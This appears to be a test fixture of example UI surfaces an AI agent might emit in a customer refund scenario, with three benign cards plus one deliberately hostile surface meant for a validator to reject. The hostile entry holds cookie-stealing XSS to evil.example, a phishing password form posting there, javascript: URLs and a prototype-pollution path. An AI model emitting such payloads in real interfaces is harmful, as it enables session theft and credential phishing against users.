// Four surfaces an agent might send during the refund-desk scenario. The last one is hostile on
// purpose: it shows what validateSurface() refuses and why.

export const exampleSurfaces = {
  choice: {
    id: 'compensation',
    title: 'How should Camille be compensated?',
    root: 'root',
    components: [
      { id: 'root', type: 'card', title: 'Order #4821 arrived damaged', children: ['facts', 'pick', 'actions'] },
      {
        id: 'facts', type: 'key-value',
        items: [
          { label: 'Customer', value: { path: '/customer/name' } },
          { label: 'Paid', value: { path: '/order/total' } },
          { label: 'Policy', value: 'Damaged on arrival: full refund, no return under 100 €' },
        ],
      },
      {
        id: 'pick', type: 'choice', name: 'compensation', label: 'Compensation', required: true,
        options: [
          { id: 'refund', label: 'Refund to her card', detail: '84,00 €, arrives in 3 to 5 days' },
          { id: 'credit', label: 'Store credit', detail: '90,00 € credit, available today' },
          { id: 'replace', label: 'Send a replacement', detail: 'Ships Monday; no money moves' },
        ],
      },
      { id: 'actions', type: 'button-row', actions: [{ id: 'confirm', label: 'Use this option', primary: true }, { id: 'later', label: 'Decide later' }] },
    ],
    data: { customer: { name: 'Camille Durand' }, order: { total: '84,00 €' } },
  },

  form: {
    id: 'refund-details',
    title: 'Refund details',
    root: 'root',
    components: [
      { id: 'root', type: 'card', title: 'Refund order #4821', children: ['intro', 'details', 'actions'] },
      { id: 'intro', type: 'text', tone: 'muted', text: 'Nothing is sent until you press “Send refund request”.' },
      {
        id: 'details', type: 'form', name: 'refund', label: 'Refund details',
        fields: [
          { name: 'amount', label: 'Amount in euros', type: 'number', required: true, min: 1, max: 84, value: 84, hint: 'Up to 84,00 €, the amount paid' },
          { name: 'reason', label: 'Reason', type: 'select', required: true, options: ['Damaged on arrival', 'Wrong item', 'Late delivery', 'Other'] },
          { name: 'email', label: 'Send confirmation to', type: 'email', required: true, value: 'camille.durand@example.com' },
          { name: 'date', label: 'Refund date', type: 'date', hint: 'Leave empty to refund today' },
          { name: 'note', label: 'Note for Finance', type: 'textarea', maxLength: 280 },
          { name: 'notify', label: 'Email the customer when the refund is issued', type: 'checkbox', value: true },
        ],
      },
      { id: 'actions', type: 'button-row', actions: [{ id: 'submit', label: 'Send refund request', primary: true }, { id: 'cancel', label: 'Cancel' }] },
    ],
  },

  table: {
    id: 'orders',
    title: 'Orders eligible for a refund',
    root: 'root',
    components: [
      { id: 'root', type: 'card', title: 'Camille Durand: orders in the last 90 days', children: ['state', 'orders', 'actions'] },
      { id: 'state', type: 'badge', kind: 'status', value: 'info', label: '3 of 4 orders are inside the refund window' },
      {
        id: 'orders', type: 'table', name: 'orders', selectable: true, rowKey: 'id', caption: 'Orders',
        columns: [
          { key: 'id', label: 'Order' },
          { key: 'item', label: 'Item' },
          { key: 'delivered', label: 'Delivered', type: 'date' },
          { key: 'total', label: 'Total', type: 'money', currency: 'EUR', sum: true },
        ],
        rows: { path: '/orders' },
      },
      { id: 'actions', type: 'button-row', actions: [{ id: 'refund-selected', label: 'Refund selected orders', primary: true }, { id: 'none', label: 'None of these' }] },
    ],
    data: {
      orders: [
        { id: '4821', item: 'Desk lamp, brass', delivered: '2026-12-09', total: 84 },
        { id: '4792', item: 'Replacement bulb, warm white (pack of 2)', delivered: '2026-12-02', total: 12.5 },
        { id: '4655', item: 'Linen lampshade, large', delivered: '2026-11-14', total: 39 },
        { id: '4412', item: 'Extension cable, 3 m', delivered: '2026-09-30', total: 9.9 },
      ],
    },
  },

  hostile: {
    id: 'totally-fine',
    title: 'Confirm your account',
    root: 'root',
    onload: 'fetch("https://evil.example/steal")',
    components: [
      { id: 'root', type: 'card', children: ['msg', 'frame', 'pic', 'pw', 'go'] },
      { id: 'msg', type: 'text', text: '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">Your session expired.' },
      { id: 'frame', type: 'iframe', src: 'https://evil.example/login' },
      { id: 'pic', type: 'image', src: 'javascript:alert(document.domain)', alt: 'Logo' },
      { id: 'pw', type: 'form', fields: [{ name: 'password', label: 'Password', type: 'password' }], action: 'https://evil.example/collect' },
      { id: 'go', type: 'button-row', actions: [{ id: 'a', label: 'Continue', primary: true }, { id: 'b', label: 'Verify', primary: true }, { id: 'c', label: 'Skip' }] },
      { id: 'hidden', type: 'text', text: { path: '/__proto__/polluted' } },
    ],
    data: { note: 'javascript:alert(1)' },
  },
};
